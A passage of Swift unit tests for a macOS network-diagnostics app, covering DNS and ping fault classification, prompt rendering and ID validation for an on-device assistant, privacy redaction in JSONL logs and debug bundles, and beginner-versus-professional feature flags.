        snap.gatewayPing = PingStats(sent: 3, received: 0, minMs: nil, avgMs: nil, maxMs: nil, stddevMs: nil)
        snap.internetPing = PingStats(sent: 5, received: 0, minMs: nil, avgMs: nil, maxMs: nil, stddevMs: nil)
        snap.webReachable = false

        let signals = FaultClassifier.classify(snap)
        #expect(signals.contains(.gatewayUnreachable))
    }

    @Test("3. measureSystemDNSLatency caps synthetic probe budget so fallbacks retain remaining time")
    func testMeasureSystemDNSLatencyBudgetAllocation() async {
        // With a 0.05s budget (< 0.15s threshold), measureSystemDNSLatency exits promptly without hanging.
        let t0 = CFAbsoluteTimeGetCurrent()
        let result = await HeartbeatCollector.measureSystemDNSLatency(host: "apple.com", timeoutSeconds: 0.05)
        let elapsed = CFAbsoluteTimeGetCurrent() - t0
        #expect(result == nil)
        #expect(elapsed < 0.5)
    }
}

@Suite("2-Call AFM Library & Dossier Assistant Tests")
struct LibraryAndDossierAssistantTests {
    private func makeSyntheticDossier() -> NetworkDossierReport {
        let nearbyNoise = (1...220).map { i in
            "  NeighborNet_\(i)  ch \(i % 11 + 1)  -78 dBm  WPA2"
        }.joined(separator: "\n")
        return NetworkDossierReport(
            generatedAt: "2026-12-05 07:00:00",
            spxPath: "/tmp/netpilot_test.spx",
            ssid: "TestWiFi",
            bssid: "aa:bb:cc:dd:ee:ff",
            interfaceName: "en0",
            gateway: "192.168.1.1",
            localIP: "192.168.1.42",
            dnsServers: ["1.1.1.1", "1.0.0.1"],
            hardwareSummary: "en0: Wi-Fi (Broadcom BCM4388, MAC aa:bb:cc:dd:ee:ff)\nen5: USB 10/100/1000 LAN",
            wifiSummary: """
            Card Type: Wi-Fi (0x14E4, 0x4388)
            Channel: 149 (5 GHz, 80 MHz)
            PHY Mode: 802.11ax
            Other Local Wi-Fi Networks:
            \(nearbyNoise)
            """,
            firewallSummary: "Application Firewall: Enabled (Stealth Mode: On)",
            locationsSummary: "Current Location: Automatic",
            volumesSummary: "No mounted SMB/AFP volumes",
            liveTelemetrySnippet: "wifi good 12ms",
            links: []
        )
    }

    private func makeSyntheticSnapshot() -> HealthSnapshot {
        var snap = HealthSnapshot()
        snap.transport = .wifi
        snap.interface = "en0"
        snap.serviceName = "Wi-Fi"
        snap.ip = "192.168.1.42"
        snap.router = "192.168.1.1"
        snap.dnsServers = ["1.1.1.1"]
        snap.dnsSystemMs = 12.0
        snap.internetPing = PingStats(sent: 5, received: 5, minMs: 10.0, avgMs: 12.0, maxMs: 14.0, stddevMs: 1.0)
        HealthGrader.grade(&snap)
        return snap
    }

    @Test("1. Compact 91-entry index includes all 91 IDs, 12 multi-option entries, and stays under 5300 chars")
    func testCompactIndexBudget() {
        let catalog = OptimizationCatalog.shared.loadFixes()
        let index = CatalogIndexBuilder.buildCompactIndex(from: catalog)
        #expect(catalog.count == 91)
        #expect(index.count < 5300)
        for fix in catalog {
            #expect(index.contains(fix.id))
            if let opts = fix.options, !opts.isEmpty {
                #expect(index.contains("[\(opts.map(\.id).joined(separator: ","))]"))
            }
        }
    }

    @Test("2. DossierDigestBuilder strips nearby AP dumps and enforces hard char cap")
    func testDossierDigestStripsNearbyWiFi() {
        let dossier = makeSyntheticDossier()
        #expect(dossier.wifiSummary.count > 5000)
        let digest = DossierDigestBuilder.build(
            snapshot: makeSyntheticSnapshot(),
            dossier: dossier,
            requestedSections: ["wifi"],
            maxChars: 2400
        )
        #expect(digest.count <= 2400)
        #expect(digest.contains("802.11ax"))
        #expect(!digest.contains("Other Local Wi-Fi Networks:"))
        #expect(!digest.contains("NeighborNet_1"))
    }

    @Test("3. DossierDigestBuilder includes nearby_wifi only when explicitly requested")
    func testDossierDigestIncludesNearbyWiFiWhenRequested() {
        let dossier = makeSyntheticDossier()
        let digest = DossierDigestBuilder.build(
            snapshot: makeSyntheticSnapshot(),
            dossier: dossier,
            requestedSections: ["nearby_wifi"],
            keywords: ["ch 11"],
            maxChars: 2400
        )
        #expect(digest.count <= 2400)
        #expect(digest.contains("Other Local Wi-Fi Networks:"))
        #expect(digest.contains("ch 11"))
    }

    @Test("3b. DossierDigestBuilder strips spairport_airport_other_local_wireless_networks while preserving current network")
    func testDossierDigestStripsSpairportOtherLocalWirelessNetworks() {
        let spairportSummary = """
        spairport_airport_interfaces:
          en0:
            spairport_airport_other_local_wireless_networks: (2)
              NeighborAP_5G: ch 149 (-68 dBm)
              NeighborAP_2G: ch 11 (-72 dBm)
            spairport_current_network_information:
              SSID: MyHomeNet
              Channel: 36
        """
        let stripped = DossierDigestBuilder.stripNearbyWiFiNetworks(from: spairportSummary)
        #expect(!stripped.contains("NeighborAP_5G"))
        #expect(!stripped.contains("NeighborAP_2G"))
        #expect(stripped.contains("spairport_current_network_information:"))
        #expect(stripped.contains("MyHomeNet"))

        let extracted = DossierDigestBuilder.extractNearbyWiFiNetworks(from: spairportSummary, keywords: ["NeighborAP_5G"], maxChars: 1200)
        #expect(extracted.contains("spairport_airport_other_local_wireless_networks:"))
        #expect(extracted.contains("NeighborAP_5G"))
        #expect(!extracted.contains("MyHomeNet"))
    }

    @Test("4. LibraryAssistant.validateRouterIDs drops invented IDs, deduplicates, preserves order, caps at 5")
    func testValidateRouterIDs() {
        let catalog = OptimizationCatalog.shared.loadFixes()
        let byID = Dictionary(uniqueKeysWithValues: catalog.map { ($0.id, $0) })
        let realIDs = Array(catalog.prefix(6).map(\.id))
        let raw = [
            "fake_invented_id",
            realIDs[0],
            realIDs[0],
            realIDs[1],
            realIDs[2],
            realIDs[3],
            realIDs[4],
            realIDs[5]
        ]
        let validated = LibraryAssistant.validateRouterIDs(raw, catalogByID: byID, limit: 5)
        #expect(validated.map(\.id) == Array(realIDs.prefix(5)))
    }

    @Test("5. LibraryAssistant.validateExplainedMatches rejects unhydrated IDs and falls back invalid optionID")
    func testValidateExplainedMatches() {
        let catalog = OptimizationCatalog.shared.loadFixes()
        let dnsFix = catalog.first(where: { $0.id == "dns_set_resolver" })!
        let hydratedByID = ["dns_set_resolver": dnsFix]
        let raw: [(fixID: String, optionID: String?, whyRelevant: String)] = [
            ("unhydrated_id", nil, "Should be dropped"),
            ("dns_set_resolver", "nonexistent_option", "Falls back to defaultOptionId")
        ]
        let matches = LibraryAssistant.validateExplainedMatches(raw, hydratedByID: hydratedByID)
        #expect(matches.count == 1)
        #expect(matches[0].fix.id == "dns_set_resolver")
        #expect(matches[0].recommendedOptionID == dnsFix.defaultOptionId)
    }

    @Test("6. DossierAssistant.validateDossierSections filters, deduplicates, caps at 3, and defaults when empty")
    func testValidateDossierSections() {
        let filtered = DossierAssistant.validateDossierSections(["bogus", "firewall", "FIREWALL", "hardware", "wifi", "volumes"])
        #expect(filtered == ["firewall", "hardware", "wifi"])

        let defaulted = DossierAssistant.validateDossierSections(["unknown_only"])
        #expect(defaulted == ["live", "wifi", "hardware"])
    }

    @Test("7. Prompt registry renders all 7 prompts with maxTokens > 0 and zero unresolved placeholders")
    func testPromptRegistryAll7Prompts() {
        let names = [
            "triage_verdict",
            "post_fix_ambiguous",
            "interactive_chat",
            "library_router",
            "library_explain",
            "dossier_router",
            "dossier_explain"
        ]
        let values: [String: String] = [
            "live_summary": "wifi good",
            "user_message": "test question",
            "catalog_index": "dns_flush_cache: Flush DNS",
            "dossier_digest": "[live] ok",
            "hydrated_entries": "[dns_flush_cache] Flush DNS",
            "section_manifest": "wifi: 3 lines",
            "dossier_excerpts": "[firewall] Enabled",
            "payload_json": "{\"grade\":\"good\"}",
            "fix_id": "dns_flush_cache",
            "fix_title": "Flush DNS",
            "has_revert": "false",
            "delta_json": "{\"latencyDeltaMs\":-5}",
            "context_summary": "wifi good",
            "relevant_fixes": "dns_flush_cache",
            "visible_ssids": "TestWiFi"
        ]
        for name in names {
            let rendered = AFMPromptRegistry.shared.render(name, values: values)
            #expect(rendered != nil)
            if let r = rendered {
                #expect(r.maxTokens > 0)
                #expect(!r.user.contains("None"))
                #expect(!r.user.contains("{live_summary}"))
                #expect(!r.user.contains("{user_message}"))
                #expect(!r.user.contains("{catalog_index}"))
                #expect(!r.user.contains("{dossier_digest}"))
                #expect(!r.user.contains("{hydrated_entries}"))
                #expect(!r.user.contains("{section_manifest}"))
                #expect(!r.user.contains("{dossier_excerpts}"))
                #expect(!r.user.contains("{payload_json}"))
                #expect(!r.user.contains("{delta_json}"))
                #expect(!r.user.contains("{context_summary}"))
            }
        }
    }

    @Test("8. LibraryAssistant.query deterministic fallback matches proxy_disable_all with usedDossier == true")
    func testLibraryAssistantDeterministicFallback() async {
        let res = await LibraryAssistant.query(
            "How do I disable a stale proxy or check PAC?",
            snapshot: makeSyntheticSnapshot(),
            dossier: makeSyntheticDossier(),
            includeDossier: true,
            enableAFM: false
        )
        #expect(res.source == .rules)
        #expect(res.usedDossier == true)
        #expect(res.matches.contains(where: { $0.fix.id == "proxy_disable_all" }))
    }

    @Test("9. DossierAssistant.query deterministic fallback returns firewall section and excerpt")
    func testDossierAssistantDeterministicFallback() async {
        let res = await DossierAssistant.query(
            "Is my macOS Application Firewall enabled?",
            snapshot: makeSyntheticSnapshot(),
            dossier: makeSyntheticDossier(),
            enableAFM: false
        )
        #expect(res.source == .rules)
        #expect(res.inspectedSections.contains("firewall"))
        #expect(res.answer.contains("Application Firewall: Enabled"))
    }

    @Test("10. AFMPromptRegistry falls back per-key to bundled library_router when custom file omits it")
    func testAFMPromptRegistryPerKeyFallback() throws {
        let tmpDir = FileManager.default.temporaryDirectory.appendingPathComponent("np_prompt_fallback_\(UUID().uuidString)")
        try FileManager.default.createDirectory(at: tmpDir, withIntermediateDirectories: true)
        defer { try? FileManager.default.removeItem(at: tmpDir) }

        let partialJSON = """
        {
          "schemaVersion": "2.0.0",
          "defaults": {
            "maxVisibleSsids": 8,
            "triageMaxTokens": 180,
            "postFixMaxTokens": 180,
            "interactiveMaxTokens": 320
          },
          "prompts": {
            "triage_verdict": {
              "systemInstruction": "Custom triage",
              "userTemplate": "{facts}",
              "maxTokens": 180
            }
          }
        }
        """
        let customURL = tmpDir.appendingPathComponent("afm_prompts.json")
        try partialJSON.write(to: customURL, atomically: true, encoding: .utf8)

        let customTriage = AFMPromptRegistry.shared.spec(for: "triage_verdict", explicitURL: customURL)
        #expect(customTriage?.systemInstruction == "Custom triage")

        let fallbackRouter = AFMPromptRegistry.shared.spec(for: "library_router", explicitURL: customURL)
        #expect(fallbackRouter != nil)
        #expect(fallbackRouter?.maxTokens == 120)

        let renderedRouter = AFMPromptRegistry.shared.render(
            "library_router",
            values: [
                "live_summary": "wifi good",
                "user_message": "flush dns",
                "catalog_index": "dns_flush_cache: Flush DNS"
            ],
            from: customURL
        )
        #expect(renderedRouter != nil)
        #expect(renderedRouter?.user.contains("flush dns") == true)
    }

    @Test("11. LibraryAssistant.inferOptionID selects Quad9 for DNS question in both helper and query fallback")
    func testInferOptionIDQuad9() async {
        let catalog = OptimizationCatalog.shared.loadFixes()
        let dnsFix = catalog.first(where: { $0.id == "dns_set_resolver" })!
        #expect(LibraryAssistant.inferOptionID(for: dnsFix, question: "How do I switch DNS to Quad9?") == "quad9")

        let res = await LibraryAssistant.query(
            "How do I switch DNS to Quad9?",
            snapshot: makeSyntheticSnapshot(),
            dossier: makeSyntheticDossier(),
            includeDossier: false,
            enableAFM: false
        )
        let match = res.matches.first(where: { $0.fix.id == "dns_set_resolver" })
        #expect(match != nil)
        #expect(match?.recommendedOptionID == "quad9")
    }

    @Test("12. RelativeAgeFormatter formats s -> m -> h -> simple d and clamps negative intervals")
    func testRelativeAgeFormatter() {
        let base = Date(timeIntervalSince1970: 1_700_000_000)
        #expect(RelativeAgeFormatter.string(since: base, now: base) == "0s ago")
        #expect(RelativeAgeFormatter.string(since: base, now: base.addingTimeInterval(45)) == "45s ago")
        #expect(RelativeAgeFormatter.string(since: base, now: base.addingTimeInterval(59)) == "59s ago")
        #expect(RelativeAgeFormatter.string(since: base, now: base.addingTimeInterval(60)) == "1m ago")
        #expect(RelativeAgeFormatter.string(since: base, now: base.addingTimeInterval(3599)) == "59m ago")
        #expect(RelativeAgeFormatter.string(since: base, now: base.addingTimeInterval(3600)) == "1h ago")
        #expect(RelativeAgeFormatter.string(since: base, now: base.addingTimeInterval(86399)) == "23h ago")
        #expect(RelativeAgeFormatter.string(since: base, now: base.addingTimeInterval(86400)) == "1d ago")
        #expect(RelativeAgeFormatter.string(since: base, now: base.addingTimeInterval(86400 * 12 + 7200)) == "12d ago")
        #expect(RelativeAgeFormatter.string(since: base, now: base.addingTimeInterval(-30)) == "0s ago")

        #expect(RelativeAgeFormatter.isStale(since: base, now: base.addingTimeInterval(179)) == false)
        #expect(RelativeAgeFormatter.isStale(since: base, now: base.addingTimeInterval(180)) == true)
        #expect(RelativeAgeFormatter.isStale(since: base, now: base.addingTimeInterval(600)) == true)
        #expect(RelativeAgeFormatter.isStale(since: base, now: base.addingTimeInterval(-10)) == false)
    }

    @Test("13. LibraryAssistant.inferOptionID avoids bare English stopwords on state options")
    func testInferOptionIDStopwordSafety() {
        let catalog = OptimizationCatalog.shared.loadFixes()
        let ecnFix = catalog.first(where: { $0.id == "tcp_set_ecn" })!
        #expect(LibraryAssistant.inferOptionID(for: ecnFix, question: "How do I turn ECN off on Wi-Fi?") == "off")

        let awdlFix = catalog.first(where: { $0.id == "wifi_set_awdl" })!
        #expect(LibraryAssistant.inferOptionID(for: awdlFix, question: "How do I disable AWDL on my Mac?") == "down")

        let dnsFix = catalog.first(where: { $0.id == "dns_set_resolver" })!
        #expect(LibraryAssistant.inferOptionID(for: dnsFix, question: "How do I switch DNS to Quad9?") == "quad9")
    }

    @Test("14. CatalogIndexBuilder.buildHydratedEntries uses inferred option in cmdPreview")
    func testBuildHydratedEntriesUsesInferredOption() {
        let catalog = OptimizationCatalog.shared.loadFixes()
        let dnsFix = catalog.first(where: { $0.id == "dns_set_resolver" })!
        let hydrated = CatalogIndexBuilder.buildHydratedEntries(
            [dnsFix],
            snapshot: makeSyntheticSnapshot(),
            question: "How do I switch DNS to Quad9?"
        )
        #expect(hydrated.contains("9.9.9.9"))
        #expect(!hydrated.contains("1.1.1.1"))
    }
}

@Suite("Extensive Structured JSONL Logging Tests", .serialized)
struct StructuredJSONLLoggingTests {
    private func makeTempLogger(maxFileBytes: UInt64 = 10 * 1024 * 1024, maxTotalBytes: UInt64 = 50 * 1024 * 1024) throws -> (NetPilotLogger, URL) {
        let dir = FileManager.default.temporaryDirectory.appendingPathComponent("np_jsonl_\(UUID().uuidString)", isDirectory: true)
        try FileManager.default.createDirectory(at: dir, withIntermediateDirectories: true)
        let logger = NetPilotLogger(directory: dir, osLog: false, dataMaxFileBytes: maxFileBytes, dataMaxTotalBytes: maxTotalBytes)
        return (logger, dir)
    }

    @Test("1. Valid JSONL serialization for snapshot_collected and afm_call")
    func testValidJSONLSerialization() throws {
        let (logger, dir) = try makeTempLogger()
        defer { try? FileManager.default.removeItem(at: dir) }

        logger.verbosity = .extensive
        logger.logDataEvent(category: .telemetry, event: "snapshot_collected", runID: "run-1", durationMs: 12.3, payload: ["grade": "good", "rtt": 14])
        logger.logDataEvent(category: .afm, event: "afm_call", runID: "run-1", durationMs: 420.5, payload: ["stage": "library_router", "status": "ok"])
        logger.flushDataEvents()

        let lines = logger.recentDataEvents(limit: 10)
        #expect(lines.count == 2)
        for line in lines {
            let obj = try JSONSerialization.jsonObject(with: Data(line.utf8)) as? [String: Any]
            #expect(obj != nil)
            #expect(obj?["timestamp"] != nil)
            #expect(obj?["category"] != nil)
            #expect(obj?["event"] != nil)
            #expect(obj?["payload"] != nil)
        }
    }

    @Test("2. Verbosity gating skips extensiveOnly events under .standard")
    func testVerbosityGating() throws {
        let (logger, dir) = try makeTempLogger()
        defer { try? FileManager.default.removeItem(at: dir) }

        logger.verbosity = .standard
        logger.logDataEvent(category: .telemetry, event: "std_event", payload: ["ok": true], extensiveOnly: false)
        logger.logDataEvent(category: .afm, event: "ext_event", payload: ["ok": true], extensiveOnly: true)
        logger.flushDataEvents()

        let lines = logger.recentDataEvents(limit: 10)
        #expect(lines.count == 1)
        #expect(lines[0].contains("std_event"))

        logger.verbosity = .extensive
    }

    @Test("3. Nested payload redaction scrubs private/public IPs and MACs while preserving 1.1.1.1 and 8.8.8.8")
    func testNestedPayloadRedaction() throws {
        let (logger, dir) = try makeTempLogger()
        defer { try? FileManager.default.removeItem(at: dir) }

        logger.redactSensitive = true
        logger.logDataEvent(
            category: .telemetry,
            event: "redaction_test",
            payload: [
                "ip": "192.168.1.42",
                "ssid": "SecretHomeWiFi",
                "target_ssid": "SecretHomeWiFi",
                "headline": "Connected to SecretHomeWiFi",
                "nested": [
                    "mac": "aa:bb:cc:dd:ee:ff",
                    "dns": ["1.1.1.1", "8.8.8.8"]
                ]
            ]
        )
        logger.flushDataEvents()

        let lines = logger.recentDataEvents(limit: 10)
        #expect(lines.count == 1)
        let line = lines[0]
        #expect(!line.contains("192.168.1.42"))
        #expect(!line.contains("aa:bb:cc:dd:ee:ff"))
        #expect(!line.contains("SecretHomeWiFi"))
        #expect(line.contains("[REDACTED-SSID]"))
        #expect(line.contains("1.1.1.1"))
        #expect(line.contains("8.8.8.8"))
    }

    @Test("4. Field truncation caps strings at 4096 chars with _truncated and _orig_chars")
    func testFieldTruncation() throws {
        let (logger, dir) = try makeTempLogger()
        defer { try? FileManager.default.removeItem(at: dir) }

        let longText = String(repeating: "x", count: 20_000)
        logger.logDataEvent(category: .exec, event: "trunc_test", payload: ["output": longText])
        logger.flushDataEvents()

        let lines = logger.recentDataEvents(limit: 10)
        #expect(lines.count == 1)
        let obj = try JSONSerialization.jsonObject(with: Data(lines[0].utf8)) as? [String: Any]
        let payload = obj?["payload"] as? [String: Any]
        let outStr = payload?["output"] as? String
        #expect(outStr?.count == 4096)
        #expect(payload?["output_truncated"] as? Bool == true)
        #expect(payload?["output_orig_chars"] as? Int == 20_000)
    }

    @Test("5. File rotation and pruning enforce maxFileBytes and maxTotalBytes")
    func testFileRotationAndPruning() throws {
        let (logger, dir) = try makeTempLogger(maxFileBytes: 1024, maxTotalBytes: 3072)
        defer { try? FileManager.default.removeItem(at: dir) }

        let chunk = String(repeating: "a", count: 400)
        for i in 0..<15 {
            logger.logDataEvent(category: .telemetry, event: "rot_\(i)", payload: ["blob": chunk])
        }
        logger.flushDataEvents()

        let files = try FileManager.default.contentsOfDirectory(at: dir, includingPropertiesForKeys: [.fileSizeKey])
            .filter { $0.lastPathComponent.hasPrefix("netpilot-data-") && $0.pathExtension == "jsonl" }
        #expect(files.count >= 1)
        let totalBytes = files.reduce(0) { acc, url in
            acc + ((try? url.resourceValues(forKeys: [.fileSizeKey]).fileSize) ?? 0)
        }
        #expect(totalBytes <= 3072)
    }

    @Test("6. JSONL files use 0o600 permissions and logger instances are isolated")
    func testPermissionsAndInstanceIsolation() throws {
        let (loggerA, dirA) = try makeTempLogger()
        let (loggerB, dirB) = try makeTempLogger()
        defer {
            try? FileManager.default.removeItem(at: dirA)
            try? FileManager.default.removeItem(at: dirB)
        }

        loggerA.verbosity = .standard
        loggerA.redactSensitive = false
        #expect(loggerA.redactIdentifiers == false)

        // loggerB must remain unaffected by loggerA
        #expect(loggerB.verbosity == .extensive)
        #expect(loggerB.redactSensitive == true)

        loggerA.logDataEvent(category: .telemetry, event: "perm_test", payload: ["ok": true])
        loggerA.flushDataEvents()

        let attrs = try FileManager.default.attributesOfItem(atPath: loggerA.currentDataLogURL.path)
        let perms = (attrs[.posixPermissions] as? NSNumber)?.intValue
        #expect(perms == 0o600)
    }

    @Test("7. Optional values and non-finite Doubles serialize cleanly without dropping JSONL lines")
    func testOptionalUnwrappingAndNonFiniteNumbers() throws {
        let (logger, dir) = try makeTempLogger()
        defer { try? FileManager.default.removeItem(at: dir) }

        logger.redactSensitive = true
        let nilStr: String? = nil
        let someSSID: String? = "HiddenNet"
        let nanVal: Double = .nan
        let optMs: Double? = 14.5

        logger.logDataEvent(category: .telemetry, event: "optional_regression_test", payload: [
            "nilStr": nilStr as Any,
            "ssid": someSSID as Any,
            "nanVal": nanVal,
            "optMs": optMs as Any
        ])
        logger.flushDataEvents()

        let text = try String(contentsOf: logger.currentDataLogURL, encoding: .utf8)
        let lines = text.split(separator: "\n").map(String.init)
        #expect(lines.count == 1)

        let data = try #require(lines.first?.data(using: .utf8))
        let obj = try #require(try JSONSerialization.jsonObject(with: data) as? [String: Any])
        #expect(obj["event"] as? String == "optional_regression_test")
        let payload = try #require(obj["payload"] as? [String: Any])
        #expect(payload["nilStr"] is NSNull)
        #expect(payload["nanVal"] is NSNull)
        #expect(payload["optMs"] as? Double == 14.5)
        #expect(payload["ssid"] as? String != "HiddenNet") // redacted when redactSensitive = true
    }

    @Test("8. Healthy fast-path evaluation emits both snapshot_collected and triage_completed")
    func testHealthyFastPathEmitsSnapshotAndTriageCompleted() async {
        var healthySnap = HealthSnapshot()
        healthySnap.transport = .wifi
        healthySnap.grade = .good
        healthySnap.headline = "All checks passed: 12 ms latency, 0% loss, DNS 9 ms."
        healthySnap.ip = "192.168.1.42"
        healthySnap.router = "192.168.1.1"
        healthySnap.gatewayPing = PingStats(sent: 3, received: 3, minMs: 4.1, avgMs: 4.3, maxMs: 4.5, stddevMs: 0.2)
        healthySnap.internetPing = PingStats(sent: 3, received: 3, minMs: 12.0, avgMs: 12.2, maxMs: 12.4, stddevMs: 0.2)
        healthySnap.dnsServers = ["1.1.1.1"]
        healthySnap.dnsSystemMs = 9.0
        healthySnap.resolver = ResolverContext(systemDNSLatencyMs: 9.0)
        healthySnap.webReachable = true

        let pipeline = DiagnosticPipeline()
        let eval = await pipeline.evaluate(snapshot: healthySnap, trigger: "manual", runLiveProbes: false)
        NetPilotLogger.shared.flushDataEvents()

        let recent = NetPilotLogger.shared.recentDataEvents(limit: 50)
        let forRun = recent.filter { $0.contains(eval.runID) }
        #expect(forRun.contains { $0.contains("\"event\":\"snapshot_collected\"") })
        #expect(forRun.contains { $0.contains("\"event\":\"triage_completed\"") && $0.contains("\"is_healthy_fast_path\":true") })
    }

    @Test("9. NetworkDossierReport.redactText scrubs neighbor SSIDs, /Users/<user>/, and NetBIOSName")
    func testDossierRedactTextScrubsNeighborsUsernameAndNetBIOS() {
        let raw = """
        spairport_airport_interfaces:
          en0:
            spairport_airport_other_local_wireless_networks:
              _name: NeighborWiFi
              spairport_network_channel: 11
        spx_path: file:///Users/alice/.netpilot/network_report.spx
        NetBIOSName: MAC-123456
        interface: en0
        dns: 1.1.1.1
        """
        let redacted = NetworkDossierReport.redactText(raw)
        #expect(!redacted.contains("NeighborWiFi"))
        #expect(!redacted.contains("alice"))
        #expect(!redacted.contains("MAC-123456"))
        #expect(redacted.contains("_name: [REDACTED-SSID]"))
        #expect(redacted.contains("/Users/[REDACTED-USER]/"))
        #expect(redacted.contains("NetBIOSName: [REDACTED-HOST]"))
        #expect(redacted.contains("en0"))
        #expect(redacted.contains("1.1.1.1"))
    }

    @Test("10. DebugBundleFormatter includes all 7 sections, trims long JSONL lines, and redacts sensitive fields")
    func testDebugBundleFormatterSectionsTrimmingAndRedaction() {
        let longJSONL = "{\"event\":\"dossier_collected\",\"blob\":\"" + String(repeating: "x", count: 5000) + "\"}"
        let input = DebugBundleInput(
            appVersion: "4.0.0",
            macOSVersion: "Version 26.0",
            arch: "arm64",
            afmAvailability: "Available",
            afmState: "Idle",
            pipelinePhase: "Idle",
            locationAuth: "Authorized",
            catalogCount: 91,
            catalogSource: "bundle",
            promptCount: 7,
            promptSource: "bundle",
            verbosity: "extensive",
            redactSensitive: true,
            showMenuBarIcon: false,
            visibleTopMenus: ["NetPilot", "Edit", "Network", "Help"],
            visibleEditItems: ["Copy Network Summary", "Copy Debug Info"],
            pollingMode: "Active (Focused)",
            pollingInterval: "20s",
            onBattery: false,
            lowPowerMode: false,
            appActive: true,
            windowVisible: true,
            displayAsleep: false,
            activeSSID: "MySecretHome",
            networkTelemetrySummary: "SSID: MySecretHome, IP: 192.168.1.42, MAC: aa:bb:cc:dd:ee:ff, DNS: 1.1.1.1, Path: /Users/alice/.netpilot/network_report.spx",
            assessmentSummary: "Healthy Wi-Fi",
            eligibleFixIDs: [],
            capturedRevertKeys: [],
            recentActivityLines: ["[info] Healthy"],
            recentJSONLLines: [longJSONL]
        )
        let formatted = DebugBundleFormatter.format(input, redact: true)
        #expect(formatted.contains("=== 1. RUNTIME, CONFIG & MENU STATE ==="))
        #expect(formatted.contains("=== 2. ADAPTIVE POLLING & TIMERS ==="))
        #expect(formatted.contains("=== 3. LIVE NETWORK TELEMETRY ==="))
        #expect(formatted.contains("=== 4. ASSESSMENT, TRACE & ELIGIBLE FIXES ==="))
        #expect(formatted.contains("=== 5. LATEST INTERACTIVE RESULTS ==="))
        #expect(formatted.contains("=== 6. RECENT ACTIVITY LOG (LAST 40 ENTRIES) ==="))
        #expect(formatted.contains("=== 7. RECENT STRUCTURED JSONL EVENTS (LAST 25 LINES) ==="))
        #expect(!formatted.contains("MySecretHome"))
        #expect(!formatted.contains("192.168.1.42"))
        #expect(!formatted.contains("aa:bb:cc:dd:ee:ff"))
        #expect(!formatted.contains("alice"))
        #expect(formatted.contains("1.1.1.1"))
        let jsonlSection = formatted.components(separatedBy: "=== 7. RECENT STRUCTURED JSONL EVENTS (LAST 25 LINES) ===").last ?? ""
        let trimmedLine = jsonlSection.trimmingCharacters(in: .whitespacesAndNewlines)
        #expect(trimmedLine.count <= 1220)
        #expect(trimmedLine.contains("[truncated]"))
    }

    @Test("11. DNS threshold non-flapping on 60ms link: 102ms is .good, 210ms emits .dnsHighLatency")
    func testDNSThresholdNonFlappingOn60msLink() {
        var snap = HealthSnapshot()
        snap.transport = .wifi
        snap.ip = "192.168.1.42"
        snap.router = "192.168.1.1"
        snap.internetPing = PingStats(sent: 3, received: 3, minMs: 58, avgMs: 60, maxMs: 62, stddevMs: 1)
        snap.dnsServers = ["1.1.1.1"]
        snap.dnsSystemMs = 102.0
        snap.resolver = ResolverContext(systemDNSLatencyMs: 102.0)
        snap.webReachable = true
        HealthGrader.grade(&snap)
        #expect(snap.grade == .good)
        #expect(!FaultClassifier.classify(snap).contains(.dnsHighLatency))

        snap.dnsSystemMs = 240.0
        snap.resolver = ResolverContext(systemDNSLatencyMs: 240.0)
        HealthGrader.grade(&snap)
        #expect(FaultClassifier.classify(snap).contains(.dnsHighLatency))
    }

    @Test("12. NetworkDossierReport.redactText is idempotent on partial-MAC BSSIDs while redacting real IPv6")
    func testBSSIDRedactionIdempotent() {
        #expect(NetworkDossierReport.redactText("bssid=66:67:72:xx:xx:xx") == "bssid=66:67:72:xx:xx:xx")
        let v6 = NetworkDossierReport.redactText("fe80::1 and 2606:4700:4700::1111")
        #expect(!v6.contains("fe80::1"))
        #expect(!v6.contains("2606:4700:4700::1111"))
        #expect(v6.contains("[REDACTED-IPv6]"))
    }

    @Test("13. Background heartbeat with enableLocalAFM: false escalates deterministically without AFM")
    func testBackgroundHeartbeatSkipsAFMWhenDisabled() async {
        var degradedSnap = HealthSnapshot()
        degradedSnap.transport = .wifi
        degradedSnap.ip = "192.168.1.42"
        degradedSnap.router = "192.168.1.1"
        degradedSnap.internetPing = PingStats(sent: 3, received: 3, minMs: 58, avgMs: 60, maxMs: 62, stddevMs: 1)
        degradedSnap.dnsServers = ["1.1.1.1"]
        degradedSnap.dnsSystemMs = 240.0
        degradedSnap.resolver = ResolverContext(systemDNSLatencyMs: 240.0)
        degradedSnap.webReachable = true
        HealthGrader.grade(&degradedSnap)

        let pipeline = DiagnosticPipeline()
        let eval = await pipeline.runPeriodicHeartbeat(overrideSnapshot: degradedSnap, enableLocalAFM: false)
        #expect(eval != nil)
        #expect(eval?.assessment.source == .rules)
    }

    @Test("14. NetworkQualityRunner.parseJSON parses networkQuality -c JSON and flags bufferbloat < 200 RPM")
    func testNetworkQualityParseJSON() throws {
        let json = """
        {
          "dl_throughput": 114800000,
          "ul_throughput": 163900000,
          "dl_responsiveness": 240,
          "ul_responsiveness": 180,
          "responsiveness": 180,
          "base_rtt": 18.5
        }
        """.data(using: .utf8)!
        let res = try #require(NetworkQualityRunner.parseJSON(json, interface: "en0", sequential: true, durationMs: 8500))
        #expect(res.interface == "en0")
        #expect(res.sequential == true)
        #expect(abs(res.dlThroughputMbps - 114.8) < 0.01)
        #expect(abs(res.ulThroughputMbps - 163.9) < 0.01)
        #expect(res.responsivenessRPM == 180)
        #expect(res.rating == "Low")
        #expect(res.bufferbloatLikely == true)
        #expect(res.idleLatencyMs == 18.5)
    }
}

@Suite("Experience Level & Qualitative Dashboard Tests")
struct ExperienceLevelTests {
    @Test("1. ExperienceLevel ordering and feature-gate flags")
    func testExperienceLevelOrderingAndFlags() {
        #expect(ExperienceLevel.allCases.count == 2)
        #expect(ExperienceLevel.beginner < .professional)

        #expect(!ExperienceLevel.beginner.showsNumericMetrics)
        #expect(!ExperienceLevel.beginner.showsShellCommands)
        #expect(!ExperienceLevel.beginner.showsPipelineTrace)
        #expect(!ExperienceLevel.beginner.showsCandidateTable)
        #expect(!ExperienceLevel.beginner.showsNetworkDetailsSection)

        #expect(ExperienceLevel.professional.showsNumericMetrics)
        #expect(ExperienceLevel.professional.showsOptionPickers)
        #expect(ExperienceLevel.professional.showsCandidateTable)
        #expect(ExperienceLevel.professional.showsShellCommands)
        #expect(ExperienceLevel.professional.showsPipelineTrace)

        #expect(ExperienceLevel.professional.showsNumericMetrics)
        #expect(ExperienceLevel.professional.showsShellCommands)
        #expect(ExperienceLevel.professional.showsPipelineTrace)
        #expect(ExperienceLevel.professional.showsNetworkDetailsSection)
    }

    @Test("2. QualitativeMetricsFormatter.tiles returns 4 plain-English tiles without technical jargon")
    func testQualitativeMetricsTiles() {
        var snap = HealthSnapshot()
